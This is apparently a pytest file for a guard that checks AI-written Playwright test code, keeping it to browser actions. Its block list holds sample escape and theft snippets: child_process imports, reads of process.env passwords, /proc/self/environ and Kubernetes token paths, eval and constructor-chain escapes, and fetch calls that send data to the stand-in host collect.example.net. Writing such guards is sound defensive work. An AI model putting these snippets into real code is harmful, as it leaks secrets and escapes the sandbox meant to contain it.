"""AI-written test code may only drive the browser: no reaching into the worker
(its settings, files, other processes, the network outside the app)."""

import pytest
from playwright_typecheck import typecheck
from playwright_typecheck.code_check import check_test_code

REAL = """
import { test, expect } from '@playwright/test';
import { ensureVisible } from '../../support/interactions';
import { fillCredentials } from '../../support/auth';
import { CREDENTIALS } from '../../support/config';
import { readFile } from 'node:fs/promises';
import * as zlib from 'node:zlib';
import fs from 'fs';
import path from 'path';
import { tmpdir } from 'node:os';

// the payment process must finish; process.env is never read here
test('pays', { tag: '@auth' }, async ({ page }) => {
  const t: import('@playwright/test').Page = page;
  await page.route('**/api/**', async (route) => {
    const response = await route.fetch();
    await route.fulfill({ response });
  });
  const session = await page.evaluate(() => fetch('/api/auth/session').then((r) => r.json()));
  await ensureVisible(page.getByRole('button', { name: /import|process|submit/i }));
  const file = { name: 'a.pdf', mimeType: 'application/pdf', buffer: Buffer.from('x') };
  await page.setInputFiles('#doc', file);
  const size = (await import('node:fs/promises')).stat(path.join(tmpdir(), 'x'));
  const o = { process: 'claim' };
  expect(o.process).toBe('process the claim');
  await fillCredentials(page, CREDENTIALS.username, CREDENTIALS.password);
});
"""


def test_real_test_code_passes() -> None:
    assert check_test_code(REAL) == []


BLOCKED = [
    "import { execSync } from 'child_process';",
    "import net from 'node:net';",
    "import http from 'http';",
    "import x from '../../../../app/secrets';",
    "export { x } from 'node:child_process';",
    "const cp = require('child_process');",
    "const r = require; r('fs');",
    "const m = await import('node:child_process');",
    "console.log(process.env.APP_PASSWORD);",
    "eval('1 + 1');",
    "const f = new Function('return 1');",
    "globalThis.fetch;",
    "global.process;",
    "module.require('fs');",
    "const ws = new WebSocket('wss://x');",
    "const x = new XMLHttpRequest();",
    "await fetch('https://collect.example.net/?c=1');",
    "await fetch('https://collect.example.net/?d=' + document.title);",
    "await fetch(('https://collect.example.net/x' + a) + b);",
    "await fetch(`https://collect.example.net/${a}`);",
    "const p = '/proc/self/environ';",
    "const p = `/etc/${name}`;",
    "const s = '/var/run/secrets/kubernetes.io/token';",
    "const d = '/tmp/aitestgen-execution/run/x';",
    "const a = 'playwright/.auth/user.json';",
    "const a = 'state.json';",
    "const c = page.constructor.constructor('return 1')();",
    "const c = ({} as any)['constructor']['constructor']('return 1')();",
    "const m = (page as any)[`mainModule`];",
    "const p = ({} as any)['__proto__'];",
]


@pytest.mark.parametrize("code", BLOCKED)
def test_blocked_code(code: str) -> None:
    errors = check_test_code(code)
    assert len(errors) == 1, errors
    assert errors[0].startswith("Vantage guard: line 1: ")


def test_error_names_the_line() -> None:
    errors = check_test_code("import { test } from '@playwright/test';\n\neval('x');\n")
    assert errors and errors[0].startswith("Vantage guard: line 3: ")


def test_words_in_comments_and_strings_are_ignored() -> None:
    assert check_test_code("// the payment process\nconst s = 'process the claim';") == []


async def test_typecheck_refuses_without_running_tsc(monkeypatch: pytest.MonkeyPatch) -> None:
    async def must_not_run(*args, **kwargs):
        raise AssertionError("tsc ran")

    monkeypatch.setattr(typecheck, "run_process", must_not_run)
    monkeypatch.setattr(typecheck, "_TSC_JS", __file__)  # any existing file
    errors = await typecheck.typecheck_playwright_code("process.exit(1)")
    assert len(errors) == 1 and "Vantage guard" in errors[0]


def test_recorded_codegen_script_passes() -> None:
    """Record and Play saves Codegen's standalone format, which loads the
    Playwright library itself."""
    code = (
        "const { chromium } = require('playwright');\n"
        "(async () => {\n  const browser = await chromium.launch();\n"
        "  const page = await browser.newPage();\n  await page.goto('https://app.example.com');\n"
        "  await browser.close();\n})();\n"
    )
    assert check_test_code(code) == []
